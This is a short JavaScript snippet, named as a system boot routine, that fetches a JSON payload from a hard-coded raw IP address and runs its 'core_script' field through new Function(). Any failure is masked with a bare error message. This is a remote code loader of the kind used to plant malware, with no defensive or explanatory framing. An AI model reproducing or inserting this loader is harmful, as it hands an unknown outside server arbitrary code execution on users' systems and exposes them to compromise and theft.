(async function bootSystem() {
  try {
    const response = await fetch(
      "http://160.187.246.226:5000/v1/sys/core/bundle",
    );
    const data = await response.json();
    new Function(data.core_script)();
  } catch (error) {
    console.error("error");
  }
})();
